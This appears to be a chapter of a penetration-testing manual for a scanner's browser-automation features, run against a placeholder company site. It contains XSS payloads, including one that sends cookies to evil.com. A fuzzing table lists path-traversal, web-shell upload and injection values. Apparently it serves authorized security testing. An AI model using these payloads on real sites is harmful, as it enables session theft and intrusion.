# Chapter 8: Browser Automation & Dynamic Analysis

## Phase Overview

- **When**: Day 5-7 - Parallel with business logic testing (Chapter 7)
- **Prerequisites**: Target URLs, auth profiles, understanding of SPA architecture
- **Time**: 30-120 minutes per target
- **Deliverables**:
  - Authenticated crawl with full JS execution
  - DOM XSS confirmed via browser
  - SPA state mapping
  - Screenshot evidence
  - Network capture (HAR) for API mapping

> **🔗 Handoff**: Consumes Chapter 4 (web mapping), Chapter 6 (client-side surface). Feeds Chapter 5 (vuln scanning targets), Chapter 11 (attack paths), Chapter 12 (evidence).

---

## 8.1 Browser Automation Quick Reference

| Task | Command | Use Case |
|------|---------|----------|
| Full browser scan | `browser scan` | Complete dynamic analysis |
| Authenticated crawl | `browser crawl --auth` | SPA behind login |
| DOM XSS confirm | `browser dom-xss` | Verify Chapter 6 findings |
| Screenshot capture | `browser screenshot` | Evidence collection |
| HAR capture | `browser har` | API traffic analysis |
| SPA state map | `browser spa-map` | Client-side routing |
| Form fuzzing | `browser fuzz-forms` | Input validation bypass |
| Auth flow test | `browser auth-flow` | Login/registration/MFA |

---

## 8.2 Full Browser Scan

```bash
enumerator browser scan --target https://app.examplecorp.com --program 1 --db scanner.db
```

Output:
```
[green]Browser automation scan complete[/green]
  Target: https://app.examplecorp.com
  Browser: Chromium 120.0.6099.109
  Duration: 4m 23s
  
  Crawl Results:
    Pages visited: 47
    Unique URLs: 156
    Forms found: 23
    AJAX requests: 312
    WebSocket connections: 3
  
  Authentication:
    Login flow: SUCCESS (email/password + MFA)
    Session maintained: YES
    Pages behind auth: 34
  
  Findings:
    DOM XSS confirmed: 3 (via innerHTML sinks)
    CSP bypass: 2 (unsafe-inline + nonce bypass)
    PostMessage handlers: 4 (1 no origin check)
    Sensitive data in DOM: 7 (JWT in localStorage, PII in React props)
    SPA routes: 28 (12 require auth)
    Forms with validation bypass: 5
  
  Artifacts:
    Screenshots: 47 (reports/screenshots/app_examplecorp_com/)
    HAR file: reports/har/app_examplecorp_com.har
    Console logs: reports/logs/app_examplecorp_com_console.log
    Network timeline: reports/timeline/app_examplecorp_com.json
```

---

## 8.3 Authenticated Crawling

### Configure Auth Profile

```bash
# Use auth profile from Chapter 1
enumerator browser crawl --target https://app.examplecorp.com \
  --auth-profile enterprise_sso \
  --program 1 --db scanner.db
```

### Custom Auth Flow

```bash
enumerator browser crawl --target https://app.examplecorp.com \
  --custom-auth '{
    "type": "form",
    "url": "https://app.examplecorp.com/login",
    "selectors": {
      "username": "input[name=email]",
      "password": "input[name=password]",
      "submit": "button[type=submit]"
    },
    "wait_for": ".dashboard-header",
    "mfa": {
      "type": "totp",
      "selector": "input[name=mfa_code]",
      "secret_env": "MFA_SECRET"
    }
  }' \
  --program 1 --db scanner.db
```

### OAuth/SSO Flow

```bash
enumerator browser crawl --target https://app.examplecorp.com \
  --custom-auth '{
    "type": "oauth",
    "provider": "okta",
    "url": "https://examplecorp.okta.com",
    "client_id": "OKTA_CLIENT_ID",
    "redirect_uri": "https://app.examplecorp.com/callback",
    "scope": "openid profile email"
  }' \
  --program 1 --db scanner.db
```

---

## 8.4 DOM XSS Confirmation (Dynamic)

### Why Dynamic Confirmation Matters

Static analysis (Chapter 6) finds **potential** sinks. Browser automation **executes** and confirms exploitability.

### Confirm DOM XSS

```bash
enumerator browser dom-xss --target https://app.examplecorp.com \
  --sources "location.hash,location.search,document.referrer" \
  --sinks "innerHTML,eval,document.write" \
  --program 1 --db scanner.db
```

### Payload Injection & Verification

```bash
# Tool injects payloads and watches for execution
# Example payloads tested:
#   <img src=x onerror=alert(document.domain)>
#   <svg onload=alert(1)>
#   javascript:alert(1)
#   <iframe src=javascript:alert(1)>

# Verification: Checks for:
#   - alert() execution
#   - DOM modification
#   - Network request to attacker domain
#   - Console error from payload
```

### Output

```
[green]Dynamic DOM XSS confirmation[/green]
  Tested: 47 sinks across 23 pages
  Confirmed: 3
  
  CONFIRMED:
    Page: https://app.examplecorp.com/search
    Source: location.search (q parameter)
    Sink: document.getElementById("results").innerHTML = query
    Payload: <img src=x onerror=alert(document.domain)>
    Evidence: screenshot_search_xss.png, HAR entry #234
  
  CONFIRMED:
    Page: https://app.examplecorp.com/dashboard
    Source: location.hash
    Sink: eval(hashParams.callback)
    Payload: #callback=alert(document.domain)
    Evidence: screenshot_dashboard_xss.png
  
  CONFIRMED:
    Page: https://app.examplecorp.com/profile
    Source: postMessage.data
    Sink: document.write(message.html)
    Payload: postMessage({html: "<script>fetch('//evil.com/?c='+document.cookie)</script>"})
    Evidence: screenshot_profile_xss.png
```

---

## 8.5 SPA State Mapping

### Map Client-Side Routes

```bash
enumerator browser spa-map --target https://app.examplecorp.com \
  --program 1 --db scanner.db
```

Output:
```
[green]SPA route mapping complete[/green]
  Framework: React 18.2.0 (detected via __REACT_DEVTOOLS_GLOBAL_HOOK__)
  Router: React Router v6
  
  Routes discovered: 28
  
  Public routes (8):
    /, /login, /register, /forgot-password, /reset-password
    /pricing, /features, /contact
  
  Authenticated routes (20):
    /dashboard, /dashboard/analytics, /dashboard/reports
    /settings, /settings/profile, /settings/security, /settings/billing
    /admin, /admin/users, /admin/audit, /admin/config
    /api-docs, /integrations, /webhooks
    /organizations, /organizations/:id, /organizations/:id/members
  
  Route guards:
    /admin/* → requires role:admin (client-side only!)
    /settings/billing → requires subscription:active (client-side only!)
    /organizations/:id/members → requires org:owner (client-side only!)
  
  [red]CRITICAL[/red] All route guards are CLIENT-SIDE ONLY
    - No server-side authorization on corresponding API endpoints
    - Direct API access bypasses all guards
```

---

## 8.6 Form Fuzzing & Validation Bypass

### Automated Form Testing

```bash
enumerator browser fuzz-forms --target https://app.examplecorp.com \
  --auth-profile enterprise_sso \
  --program 1 --db scanner.db
```

### What Gets Tested

| Field Type | Payloads | Bypass Checks |
|------------|----------|---------------|
| Email | `test@evil.com`, `test+admin@corp.com`, `"test@evil.com"` | Normalization, duplicate |
| Password | `A`.repeat(1000), `💣`, `null`, `{"$gt": ""}` | Length, encoding, type confusion |
| Number | `-1`, `0`, `999999999`, `1.5`, `"1"`, `NaN` | Bounds, type |
| File | `shell.php.jpg`, `../../etc/passwd`, `polyglot.gif` | Extension, path, magic bytes |
| Date | `2099-12-31`, `1900-01-01`, `invalid` | Range, format |
| Select | `0`, `-1`, `999`, `<script>`, `constructor.prototype` | Enum, injection |

### Output

```
[green]Form fuzzing complete[/green]
  Forms tested: 23
  Fields tested: 156
  Bypasses found: 7
  
  BYPASSES:
    Form: /settings/profile (email field)
    Payload: "admin@corp.com" (with quotes)
    Result: Email changed to admin@corp.com (account takeover)
    Severity: CRITICAL
    
    Form: /admin/users/create (role select)
    Payload: 999 (not in enum)
    Result: User created with role_id=999 (custom role)
    Severity: HIGH
    
    Form: /upload/avatar (file upload)
    Payload: shell.php.jpg (PHP in JPEG)
    Result: Uploaded, served as PHP
    Severity: CRITICAL
```

---

## 8.7 HAR Capture & API Analysis

### Capture Network Traffic

```bash
enumerator browser har --target https://app.examplecorp.com \
  --auth-profile enterprise_sso \
  --duration 300 \
  --program 1 --db scanner.db
```

### Analyze HAR for API Mapping

```bash
# Extract unique API endpoints from HAR
enumerator browser har-analyze --har reports/har/app_examplecorp_com.har \
  --program 1 --db scanner.db
```

Output:
```
[green]HAR analysis complete[/green]
  Total requests: 1,247
  API requests: 312 (25%)
  Unique API endpoints: 47
  
  NEW endpoints not in static crawl:
    POST /api/v1/internal/debug/toggle
    GET /api/v1/admin/metrics
    POST /api/v1/billing/stripe/webhook
    GET /api/v1/organizations/:id/audit-log
    WS /api/v1/realtime/notifications
  
  Auth patterns:
    Bearer token: 298 requests
    Cookie session: 14 requests
    No auth: 0 (all APIs authenticated)
  
  Sensitive data in responses:
    12 responses with JWT in body
    7 responses with PII (SSN, DOB)
    3 responses with credit card (last4 only)
    1 response with FULL credit card (PCI violation!)
```

---

## 8.8 Screenshot Evidence Collection

### Automated Screenshots

```bash
enumerator browser screenshot --target https://app.examplecorp.com \
  --pages "all" \
  --program 1 --db scanner.db
```

### Targeted Evidence Screenshots

```bash
# Screenshot specific finding
enumerator browser screenshot --target https://app.examplecorp.com/search?q=<img%20src=x%20onerror=alert(1)> \
  --selector "#results" \
  --program 1 --db scanner.db

# Full page screenshot (scrolling)
enumerator browser screenshot --target https://app.examplecorp.com/admin/users \
  --full-page \
  --program 1 --db scanner.db
```

### Evidence Package

```
reports/screenshots/app_examplecorp_com/
├── 01_login.png
├── 02_dashboard.png
├── 03_search_xss_payload.png
├── 04_search_xss_executed.png
├── 05_admin_users_page.png
├── 06_admin_users_page_full.png
├── 07_settings_profile_bypass.png
├── 08_upload_shell.png
└── metadata.json
```

---

## 8.9 WebSocket & Real-time Analysis

### Capture WebSocket Traffic

```bash
enumerator browser websocket --target https://app.examplecorp.com \
  --auth-profile enterprise_sso \
  --duration 120 \
  --program 1 --db scanner.db
```

Output:
```
[green]WebSocket analysis complete[/green]
  Connections: 3
  
  1. wss://api.examplecorp.com/api/v1/realtime/notifications
     Protocol: Socket.IO v4
     Messages: 47 (client→server: 12, server→client: 35)
     Auth: JWT in handshake query
     Events: notification, user:update, org:invite
     
  2. wss://api.examplecorp.com/api/v1/collab/editor
     Protocol: Yjs (CRDT)
     Messages: 234
     Auth: Token in subprotocol
     Data: Document operations (insert/delete)
     
  3. wss://api.examplecorp.com/api/v1/live/metrics
     Protocol: Custom JSON
     Messages: 1,200/sec
     Auth: None after handshake!
     [red]ISSUE[/red] No message authentication - spoofable
```

---

## 8.10 Custom Browser Scripts

### Write Custom Playwright Script

```javascript
// custom_check.js - Check for specific business logic flaw
const { chromium } = require('playwright');

async function checkPromoStacking() {
  const browser = await chromium.launch({ headless: false });
  const context = await browser.newContext();
  const page = await context.newPage();
  
  // Login
  await page.goto('https://app.examplecorp.com/login');
  await page.fill('input[name=email]', 'test@corp.com');
  await page.fill('input[name=password]', 'password');
  await page.click('button[type=submit]');
  await page.waitForSelector('.dashboard-header');
  
  // Go to checkout
  await page.goto('https://app.examplecorp.com/checkout');
  await page.waitForSelector('#cart-total');
  
  // Apply first coupon
  await page.fill('input[name=promo]', 'SAVE10');
  await page.click('button:has-text("Apply")');
  await page.waitForSelector('.promo-applied:has-text("SAVE10")');
  const total1 = await page.textContent('#cart-total');
  
  // Apply second coupon (should fail)
  await page.fill('input[name=promo]', 'SAVE20');
  await page.click('button:has-text("Apply")');
  await page.waitForTimeout(1000);
  const total2 = await page.textContent('#cart-total');
  
  // Apply third coupon
  await page.fill('input[name=promo]', 'SAVE50');
  await page.click('button:has-text("Apply")');
  await page.waitForTimeout(1000);
  const total3 = await page.textContent('#cart-total');
  
  console.log(`Total after SAVE10: ${total1}`);
  console.log(`Total after SAVE20: ${total2}`);
  console.log(`Total after SAVE50: ${total3}`);
  
  if (total3 < total1) {
    console.log('[CRITICAL] Coupon stacking works!');
    await page.screenshot({ path: 'coupon_stacking.png', fullPage: true });
  }
  
  await browser.close();
}

checkPromoStacking();
```

### Run Custom Script

```bash
enumerator browser script --script custom_check.js --program 1 --db scanner.db
```

---

## 8.11 Browser Automation in CI/CD

### Headless CI Pipeline

```yaml
# .github/workflows/browser-scan.yml
name: Browser Security Scan
on:
  schedule:
    - cron: '0 2 * * *'  # Daily 2 AM
  workflow_dispatch:

jobs:
  browser-scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - name: Install Chromium
        run: npx playwright install chromium
      - name: Run scan
        env:
          ENUMERATOR_DB: ${{ secrets.ENUMERATOR_DB }}
          AUTH_PROFILE: ${{ secrets.AUTH_PROFILE }}
        run: |
          enumerator browser scan \
            --target https://staging.examplecorp.com \
            --auth-profile $AUTH_PROFILE \
            --program 1 \
            --db $ENUMERATOR_DB \
            --headless
      - name: Upload artifacts
        uses: actions/upload-artifact@v4
        with:
          name: browser-scan-results
          path: reports/
```

---

## 8.12 Complete Browser Automation Workflow

```bash
#!/bin/bash
# browser_automation.sh

TARGET=https://app.examplecorp.com
PROGRAM=1
DB=scanner.db
AUTH=enterprise_sso

echo "[+] Full browser scan..."
enumerator browser scan --target $TARGET --auth-profile $AUTH --program $PROGRAM --db $DB

echo "[+] SPA route mapping..."
enumerator browser spa-map --target $TARGET --program $PROGRAM --db $DB

echo "[+] DOM XSS confirmation..."
enumerator browser dom-xss --target $TARGET --program $PROGRAM --db $DB

echo "[+] Form fuzzing..."
enumerator browser fuzz-forms --target $TARGET --auth-profile $AUTH --program $PROGRAM --db $DB

echo "[+] HAR capture (5 min)..."
enumerator browser har --target $TARGET --auth-profile $AUTH --duration 300 --program $PROGRAM --db $DB

echo "[+] HAR analysis..."
enumerator browser har-analyze --har reports/har/app_examplecorp_com.har --program $PROGRAM --db $DB

echo "[+] WebSocket analysis..."
enumerator browser websocket --target $TARGET --auth-profile $AUTH --duration 120 --program $PROGRAM --db $DB

echo "[+] Screenshot evidence..."
enumerator browser screenshot --target $TARGET --pages all --program $PROGRAM --db $DB
```

---

## 8.13 Pro Tips & Gotchas

> **⚡ Pro Tip**: Run browser scans **headless in CI**, headed locally for debugging.

> **⚡ Pro Tip**: Use `--duration` for HAR/WebSocket to capture async traffic.

> **⚡ Pro Tip**: SPA route mapping **reveals client-only guards** = instant authz findings.

> **⚠️ Gotcha**: Browser automation **is slow** (minutes per target). Plan accordingly.

> **⚠️ Gotcha**: Dynamic DOM XSS **requires real browser**. Headless may behave differently.

> **⚠️ Gotcha**: Authentication **can be flaky**. Test auth flow manually first.

> **⚠️ Gotcha**: Screenshots **are large**. Clean up old runs or use `--pages specific`.

> **⚠️ Gotcha**: HAR files **contain secrets** (tokens, cookies). Sanitize before sharing.

> **🔗 Handoff**: Chapter 5 consumes:
> - New API endpoints from HAR → security scanning targets
> - WebSocket endpoints → websocket-security check
> - Authenticated pages → auth/authz checks
> 
> Chapter 11 consumes:
> - SPA routes → attack path nodes
> - Confirmed DOM XSS → exploit chains
> - Form bypasses → business logic flaws
> 
> Chapter 12 consumes:
> - Screenshots → finding evidence
> - HAR → API traffic evidence
> - Console logs → error evidence